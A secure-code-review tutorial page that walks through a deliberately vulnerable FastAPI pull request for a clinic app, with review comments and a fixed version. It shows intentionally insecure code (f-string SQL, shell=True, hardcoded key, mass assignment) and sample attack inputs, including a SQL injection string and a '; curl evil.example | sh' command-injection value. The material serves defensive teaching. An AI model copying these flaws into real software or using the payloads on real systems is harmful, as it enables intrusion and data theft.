---
title: Secure code review
description: What to look for when reviewing code for security, a practical checklist, and a worked FastAPI pull request with the review comments you would leave.
sidebar:
  order: 2
---

Code review is where a second pair of eyes catches what tests and tools miss. This page shows how to review a pull request with security in mind, using a checklist and a realistic ClinicLite diff.

## Why it matters

Think of a pharmacist checking a prescription before handing it over. The doctor is skilled and usually right. The pharmacist is not redoing the diagnosis; they are checking a short list of things that cause real harm: the dose, the allergy, the drug interaction. That narrow, practiced check catches a surprising number of errors.

[**Secure code review**](/start-here/glossary/#secure-code-review) is the same idea. You are not rewriting the feature. You are reading the change with a short list of questions about trust: who is calling this, what can they control, and what can they reach? Scanners such as [**SAST**](/start-here/glossary/#sast) tools are good at patterns, but they cannot know that patients must never see another clinic's lab results. Only a human who understands ClinicLite's rules can spot a missing tenant check.

Review is also where most [**authorization**](/start-here/glossary/#authorization) bugs die cheaply. A broken object check caught in review is a one-line comment. The same bug in production is an [**IDOR**](/start-here/glossary/#idor) leak of [**PHI**](/start-here/glossary/#phi).

## How it works

### Follow the data, not the files

Start with the question "where does untrusted input enter, and where does it end up?" Security people call the entry points *sources* (request body, query string, headers, uploaded files, webhook payloads, LLM output) and the dangerous destinations *sinks* (SQL queries, shell commands, file paths, HTML rendering, outbound HTTP requests, logs). A bug usually needs a path from a source to a sink with no check in between.

```text
 SOURCE                     CHECKS (should be here)              SINK
 +-----------------+       +------------------------+       +----------------+
 | request body    | ----> | validate type/shape    | ----> | SQL query      |
 | path params     |       | authenticate caller    |       | shell command  |
 | headers, files  |       | authorize this object  |       | file path      |
 | webhook / LLM   |       | encode for the sink    |       | HTML, logs     |
 +-----------------+       +------------------------+       +----------------+
        ^                                                          |
        |____________ the reviewer traces each arrow ______________|
```

### Review in passes

Trying to see everything at once means seeing nothing. Do two or three quick passes instead:

1. *Context pass.* Read the PR description and linked ticket. What is the feature, who uses it, and does it cross a [**trust boundary**](/start-here/glossary/#trust-boundary)? If the change adds a new boundary, ask whether the [threat model](/sdlc/threat-modeling-stride/) needs updating.
2. *Data pass.* For each new route or handler, trace sources to sinks.
3. *Checklist pass.* Run through the checklist below, skipping items that do not apply.

### A review checklist

- *Authentication:* is every new route protected? Does it use the shared auth dependency rather than a hand-rolled check?
- *Authorization:* does it check the caller may act on *this specific object*, including the tenant (clinic)?
- *Input validation:* are inputs typed with Pydantic models, with sizes and formats bounded? Can a client set fields it should not ([**mass assignment**](/start-here/glossary/#mass-assignment))?
- *Injection:* are queries parameterised? Any `subprocess`, `eval`, f-strings in SQL, or template rendering of user input?
- *Output and errors:* do errors or logs expose stack traces, tokens or PHI?
- *Secrets:* any keys, passwords or tokens in code, tests or config?
- *Crypto and randomness:* uses `secrets`, not `random`, for tokens; no home-made crypto.
- *Outbound calls:* can the user control a URL the server fetches ([**SSRF**](/start-here/glossary/#ssrf))?
- *Dependencies:* new packages? Are they real, maintained and pinned? See [supply chain security](/sdlc/supply-chain/).
- *Tests:* is there a test proving a user from clinic A cannot touch clinic B's data?

## A worked example

A teammate opens a PR adding "download lab result as PDF" and "update my profile". Here is the diff.

:::caution[Vulnerable code]
This snippet is deliberately insecure so you can see the flaw. Do not copy it into a real app.
:::

```python
# VULNERABLE
# app/routers/labs.py  (new file in the PR)
import logging
import subprocess
from fastapi import APIRouter, Depends, Request
from fastapi.responses import FileResponse
from sqlalchemy import text
from app.db import get_session
from app.auth import get_current_user

router = APIRouter()
log = logging.getLogger(__name__)
API_KEY = "sk-live-4f9a2c..."  # PDF render service

@router.get("/labs/{lab_id}/pdf")
def lab_pdf(lab_id: str, user=Depends(get_current_user), db=Depends(get_session)):
    row = db.execute(text(f"SELECT * FROM lab_results WHERE id = '{lab_id}'")).first()
    out = f"/tmp/{lab_id}.pdf"
    subprocess.run(f"render-pdf --key {API_KEY} --id {lab_id} --out {out}", shell=True)
    log.info("rendered lab %s for %s: %s", lab_id, user.email, row)
    return FileResponse(out)

@router.patch("/me")
async def update_me(request: Request, user=Depends(get_current_user), db=Depends(get_session)):
    body = await request.json()
    for key, value in body.items():
        setattr(user, key, value)
    db.commit()
    return user
```

### The review comments you would leave

Good review comments name the problem, the impact and a concrete fix. They are about the code, never the person.

1. *Line `SELECT ... WHERE id = '{lab_id}'`:* This builds SQL with an f-string, so `lab_id` like `x' OR '1'='1` returns every row. That is [**SQL injection**](/start-here/glossary/#sql-injection). Please use a bound parameter: `text("... WHERE id = :id")` with `{"id": lab_id}`.
2. *Same query, authorization:* Even with a parameter, any logged-in patient can fetch any lab by ID. Please filter by `patient_id` and `clinic_id` from the token, and return 404 if no row matches.
3. *`subprocess.run(..., shell=True)`:* `lab_id` is a path parameter and reaches a shell, so `; curl evil.example | sh` runs on our pod. That is [**command injection**](/start-here/glossary/#command-injection). Use a list of arguments without `shell=True`, and validate `lab_id` as a UUID first.
4. *`API_KEY = "sk-live-..."`:* A live [**secret**](/start-here/glossary/#secret) is now in git history. Please rotate it today and load it from the environment. See [secrets management](/sdlc/secrets-management/).
5. *`/tmp/{lab_id}.pdf`:* A crafted ID could write outside `/tmp`, and two requests can collide. Use `tempfile.mkstemp` and a UUID-typed parameter.
6. *`log.info(... user.email, row)`:* This writes the patient's email and full lab row into our logs, which are not meant to hold PHI. Log the IDs only. See [logging without leaking](/data/logging-without-leaking/).
7. *`update_me` with `setattr` loop:* A patient can send `{"role": "clinician", "clinic_id": 7}` and promote themselves. Please accept a Pydantic model with only the editable fields.
8. *Tests:* Please add a test where patient A requests patient B's lab and gets 404.

### The fixed version

```python
# FIXED
# app/routers/labs.py
import logging
import os
import subprocess
import tempfile
from uuid import UUID
from fastapi import APIRouter, Depends, HTTPException
from fastapi.responses import FileResponse
from pydantic import BaseModel, Field
from sqlalchemy import text
from app.db import get_session
from app.auth import get_current_user

router = APIRouter()
log = logging.getLogger(__name__)

@router.get("/labs/{lab_id}/pdf")
def lab_pdf(lab_id: UUID, user=Depends(get_current_user), db=Depends(get_session)):
    row = db.execute(
        text("SELECT id FROM lab_results "
             "WHERE id = :id AND patient_id = :pid AND clinic_id = :cid"),
        {"id": str(lab_id), "pid": user.patient_id, "cid": user.clinic_id},
    ).first()
    if row is None:
        raise HTTPException(status_code=404)
    fd, out = tempfile.mkstemp(suffix=".pdf")
    os.close(fd)
    subprocess.run(["render-pdf", "--id", str(lab_id), "--out", out],
                   check=True, timeout=20,
                   env={"RENDER_KEY": os.environ["RENDER_KEY"], "PATH": "/usr/bin"})
    log.info("lab_pdf rendered lab_id=%s user_id=%s", lab_id, user.id)
    return FileResponse(out, media_type="application/pdf")

class ProfileUpdate(BaseModel):
    display_name: str | None = Field(default=None, max_length=80)
    phone: str | None = Field(default=None, max_length=20)

@router.patch("/me")
def update_me(patch: ProfileUpdate, user=Depends(get_current_user), db=Depends(get_session)):
    for key, value in patch.model_dump(exclude_unset=True).items():
        setattr(user, key, value)
    db.commit()
    return {"id": user.id, "display_name": user.display_name}
```

The `setattr` loop is now safe because the model only allows two fields. The response also returns a small, explicit shape instead of the whole user object.

## Common mistakes

- *Approving because tests pass.* Tests prove the feature works for the honest user. They rarely prove a dishonest user is stopped, unless someone wrote that test.
- *Reviewing only the diff.* The bug is often in what the diff *does not* touch, such as a missing dependency on the router. Open the surrounding file.
- *Giant pull requests.* Nobody reviews 2,000 lines carefully. Ask for smaller PRs, especially for auth and data access changes.
- *Vague comments.* "This looks insecure" teaches nothing. Name the input, the sink, the impact and the fix.
- *Relying on tools alone.* Scanners catch patterns, not business rules. Pair review with the [tools in SAST, SCA and DAST](/sdlc/sast-sca-dast/).
- *Blame.* If reviews feel like trials, people hide risky code. Keep comments about the code.

## Try it yourself

1. Copy the vulnerable snippet into a local FastAPI toy project with a SQLite database.
2. Write a test that exploits each issue: SQL injection, another patient's lab, mass assignment to `role`.
3. Apply the fixes and confirm every test now fails to exploit.
4. Run Semgrep locally (`semgrep --config p/python app/`) and note which of the eight comments it found and which it missed.
5. For more practice, review the source of OWASP Juice Shop (run locally via Docker) and find one authorization bug by reading code.

## Key terms

- [**Secure code review**](/start-here/glossary/#secure-code-review): reading a change specifically for security flaws.
- [**SQL injection**](/start-here/glossary/#sql-injection): user input changing the meaning of a SQL query.
- [**Command injection**](/start-here/glossary/#command-injection): user input running as shell commands.
- [**Mass assignment**](/start-here/glossary/#mass-assignment): a client setting fields it should not control.
- [**IDOR**](/start-here/glossary/#idor): accessing another user's object by changing its ID.
- [**Secret**](/start-here/glossary/#secret): a value that grants access, such as an API key.
- [**SAST**](/start-here/glossary/#sast): automated scanning of source code for flaws.

## Go deeper

- [OWASP Code Review Guide](https://owasp.org/www-project-code-review-guide/)
- [OWASP Authorization Cheat Sheet](https://cheatsheetseries.owasp.org/cheatsheets/Authorization_Cheat_Sheet.html)
- [OWASP Input Validation Cheat Sheet](https://cheatsheetseries.owasp.org/cheatsheets/Input_Validation_Cheat_Sheet.html)
- [CWE-89: SQL Injection](https://cwe.mitre.org/data/definitions/89.html)
- [FastAPI security tutorial](https://fastapi.tiangolo.com/tutorial/security/)
